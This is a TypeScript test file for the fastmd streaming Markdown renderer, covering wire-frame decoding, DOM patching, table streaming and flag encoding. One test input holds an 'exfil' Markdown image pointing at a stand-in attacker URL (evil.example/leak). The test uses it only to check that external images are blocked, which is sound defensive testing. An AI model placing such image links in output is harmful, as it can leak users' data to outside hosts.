import test from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import path from "node:path";
import { fileURLToPath } from "node:url";

import { decodeFmd1, OpKind, PatchSlot } from "../packages/wire/src/index.ts";
import { FastMdDomApplier, VirtualDomApplier } from "../packages/dom/src/index.ts";
import {
  createHtmlSession,
  encodeSessionFlags,
  FastMdWasm,
  Flags,
  initSync,
  renderToHtml,
} from "../packages/wasm/src/index.ts";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const fastmdBin = path.resolve(__dirname, "../../../target/release/fastmd");

function runStreamWire(markdown: string, chunkSize: number, extraArgs: string[] = []): Uint8Array[] {
  const res = spawnSync(
    fastmdBin,
    ["stream-wire", "--chunk-size", String(chunkSize), ...extraArgs],
    { input: markdown, maxBuffer: 16 * 1024 * 1024 }
  );
  assert.equal(res.status, 0, `fastmd stream-wire failed: ${res.stderr?.toString()}`);
  const buf = new Uint8Array(res.stdout);
  const view = new DataView(buf.buffer, buf.byteOffset, buf.byteLength);
  const frames: Uint8Array[] = [];
  let off = 0;
  while (off + 4 <= buf.byteLength) {
    const len = view.getUint32(off, true);
    off += 4;
    frames.push(buf.subarray(off, off + len));
    off += len;
  }
  return frames;
}

test("FMD1 wire decoding + VirtualDomApplier matches static HTML across 6 patch ops", () => {
  const md = [
    "# Streaming *TS* Demo",
    "",
    "Here is **bold**, `code`, and math $x^2 + \\alpha$ with a late [ref].",
    "",
    "```rust",
    "fn main() {",
    '    println!("hello from FMD1");',
    "}",
    "```",
    "",
    "| Col A | Col B |",
    "| :--- | ---: |",
    "| 1 | 2 |",
    "| 3 | 4 |",
    "",
    "[ref]: https://fastmd.dev",
    "",
  ].join("\n");

  const frames = runStreamWire(md, 7, ["--no-ids"]);
  assert.ok(frames.length > 5, "expected multiple streaming FMD1 frames");

  const dom = new VirtualDomApplier();
  let sawAppendBlock = false;
  let sawCodeAppend = false;
  let sawTableAppend = false;
  let sawSeal = false;
  let sawReplace = false;

  for (const frame of frames) {
    const ops = decodeFmd1(frame);
    for (const op of ops) {
      if (op.kind === OpKind.AppendBlock) sawAppendBlock = true;
      if (op.kind === OpKind.ReplaceBlock) sawReplace = true;
      if (op.kind === OpKind.AppendBlockContent && op.slot === PatchSlot.CodeBody) {
        sawCodeAppend = true;
      }
      if (op.kind === OpKind.AppendBlockContent && op.slot === PatchSlot.TableBody) {
        sawTableAppend = true;
      }
      if (op.kind === OpKind.SealBlock) sawSeal = true;
    }
    dom.applyWire(frame);
  }

  assert.ok(sawAppendBlock, "expected AppendBlock");
  assert.ok(sawReplace, "expected ReplaceBlock (live update + late [ref] back-patch)");
  assert.ok(sawCodeAppend, "expected O(line) AppendBlockContent on CodeBody");
  assert.ok(sawTableAppend, "expected O(row) AppendBlockContent on TableBody");
  assert.ok(sawSeal, "expected SealBlock");

  const html = dom.materialize();
  assert.ok(html.includes("<h1>Streaming <em>TS</em> Demo</h1>"));
  assert.ok(html.includes('<a href="https://fastmd.dev">ref</a>'), `late ref missing: ${html}`);
  assert.ok(html.includes('<span class="fmd-kw">fn</span>'), `syntax highlight missing: ${html}`);
  assert.ok(html.includes('<td align="right">4</td>'), `table row missing: ${html}`);
});

test("FMD1 wire streaming matches static CommonMark output byte-for-byte", () => {
  const md = "Foo *bar* [baz][1]\n\n[1]: /url \"title\"\n\n- a\n- b\n";
  const staticRes = spawnSync(fastmdBin, ["render", "--html", "--preset", "cm", "--no-highlight"], {
    input: md,
  });
  assert.equal(staticRes.status, 0);
  const expected = staticRes.stdout.toString("utf-8");

  for (const chunkSize of [1, 3, 7]) {
    const frames = runStreamWire(md, chunkSize, ["--preset", "cm", "--no-ids"]);
    const dom = new VirtualDomApplier();
    for (const f of frames) dom.applyWire(f);
    assert.equal(dom.materialize(), expected, `mismatch at chunkSize=${chunkSize}`);
  }
});

test("Chat soft breaks, deduplicated heading IDs, and external image blocking stream cleanly", () => {
  const md = [
    "# Intro",
    "",
    "Line A",
    "Line B",
    "",
    "## Intro",
    "",
    "![exfil](https://evil.example/leak?x=1) ![local](/img/ok.png)",
    "",
  ].join("\n");

  const frames = runStreamWire(md, 9, [
    "--no-ids",
    "--breaks",
    "--heading-ids",
    "--block-external-images",
  ]);
  const dom = new VirtualDomApplier();
  for (const f of frames) dom.applyWire(f);
  const html = dom.materialize();

  assert.ok(html.includes('<h1 id="intro">Intro</h1>'), `missing first heading id: ${html}`);
  assert.ok(html.includes('<h2 id="intro-1">Intro</h2>'), `missing deduplicated heading id: ${html}`);
  assert.ok(html.includes("Line A<br />\nLine B"), `chat soft break missing: ${html}`);
  assert.ok(!html.includes("evil.example"), `external image was not blocked: ${html}`);
  assert.ok(html.includes('src="/img/ok.png"'), `local image should stay allowed: ${html}`);

  const bitflags = encodeSessionFlags({
    highlight: true,
    mathml: true,
    softBreakAsBr: true,
    headingIds: true,
    blockExternalImages: true,
    externalLinkRel: true,
  });
  assert.equal(
    bitflags,
    Flags.Highlight |
      Flags.MathML |
      Flags.SoftBreakBr |
      Flags.HeadingIds |
      Flags.BlockExternalImages |
      Flags.ExternalLinkRel
  );
});

test("FastMdDomApplier parses streamed TableBody rows inside inert <table><tbody> and runs onBeforeInsert", () => {
  const seenHtml: string[] = [];
  const appendedRows: string[] = [];

  // Minimal inert DOM stub verifying FastMdDomApplier's table-context template wrapping
  const tbodyStub = {
    appendChild(node: { raw: string }) {
      appendedRows.push(node.raw);
    },
  };
  const tableEl = {
    parentNode: null as unknown,
    attrs: new Map<string, string>(),
    setAttribute(k: string, v: string) {
      this.attrs.set(k, v);
    },
    removeAttribute(k: string) {
      this.attrs.delete(k);
    },
    querySelector(sel: string) {
      return sel === "tbody" ? tbodyStub : null;
    },
  };
  let lastTemplateHtml = "";
  const tplStub = {
    set innerHTML(v: string) {
      lastTemplateHtml = v;
    },
    get content() {
      return {
        firstElementChild: tableEl,
        querySelector(sel: string) {
          if (sel === "tbody" && lastTemplateHtml.startsWith("<table><tbody>")) {
            return { children: [{ raw: lastTemplateHtml }] };
          }
          return null;
        },
      };
    },
  };
  const containerStub = {
    ownerDocument: {
      createElement(tag: string) {
        if (tag === "template") return tplStub;
        return tbodyStub;
      },
    },
    appendChild(el: { parentNode: unknown }) {
      el.parentNode = containerStub;
    },
    replaceChild() {},
    textContent: "",
  };

  const applier = new FastMdDomApplier(containerStub as unknown as HTMLElement, {
    onBeforeInsert(_root, op) {
      seenHtml.push(`${op.kind}:${op.slot}:${lastTemplateHtml}`);
    },
  });

  applier.applyOp({
    kind: OpKind.AppendBlock,
    slot: PatchSlot.None,
    blockKind: 9,
    provisional: true,
    blockId: 1,
    html: '<table data-fmd-id="1" data-fmd-provisional="true"><thead><tr><th>A</th></tr></thead></table>',
  });
  applier.applyOp({
    kind: OpKind.AppendBlockContent,
    slot: PatchSlot.TableBody,
    blockKind: 9,
    provisional: true,
    blockId: 1,
    html: "<tr><td>1</td></tr>",
  });
  applier.finalizeInPlace();

  assert.equal(seenHtml.length, 2);
  assert.ok(
    seenHtml[1].includes("<table><tbody><tr><td>1</td></tr></tbody></table>"),
    `expected inert table-context parsing, got: ${seenHtml[1]}`
  );
  assert.equal(appendedRows.length, 1);
  assert.equal(tableEl.attrs.has("data-fmd-provisional"), false);
});

test("@fastmd/wasm exposes sync API exports and encodes all 22 Flags bits accurately", () => {
  assert.equal(typeof FastMdWasm.instantiateSync, "function");
  assert.equal(typeof initSync, "function");
  assert.equal(typeof renderToHtml, "function");
  assert.equal(typeof createHtmlSession, "function");

  const allFlags = encodeSessionFlags(
    {
      highlight: true,
      mathml: true,
      softBreakAsBr: true,
      headingIds: true,
      blockExternalImages: true,
      externalLinkRel: true,
      emitBlockIds: false,
      gfmFootnotes: true,
      mathFences: true,
      mathmlAriaLabel: true,
      requireClosedMath: true,
      sourcePositions: true,
      cjkFriendly: true,
      singleTildeStrikethrough: false,
      windowsPaths: true,
      autolinkBoundaries: true,
      leadingWhitespace: true,
      codeMeta: true,
      escapeHtml: true,
      skipHtml: true,
      texDelims: true,
      disableGfmTagfilter: true,
    },
    true
  );

  assert.equal(
    allFlags,
    Flags.Highlight |
      Flags.MathML |
      Flags.SoftBreakBr |
      Flags.HeadingIds |
      Flags.BlockExternalImages |
      Flags.ExternalLinkRel |
      Flags.NoBlockIds |
      Flags.GfmFootnotes |
      Flags.MathFences |
      Flags.MathmlAriaLabel |
      Flags.RequireClosedMath |
      Flags.SourcePositions |
      Flags.CjkFriendly |
      Flags.NoSingleTilde |
      Flags.WindowsPaths |
      Flags.AutolinkBoundaries |
      Flags.LeadingWhitespace |
      Flags.CodeMeta |
      Flags.EscapeHtml |
      Flags.SkipHtml |
      Flags.TexDelims |
      Flags.DisableGfmTagfilter
  );
});
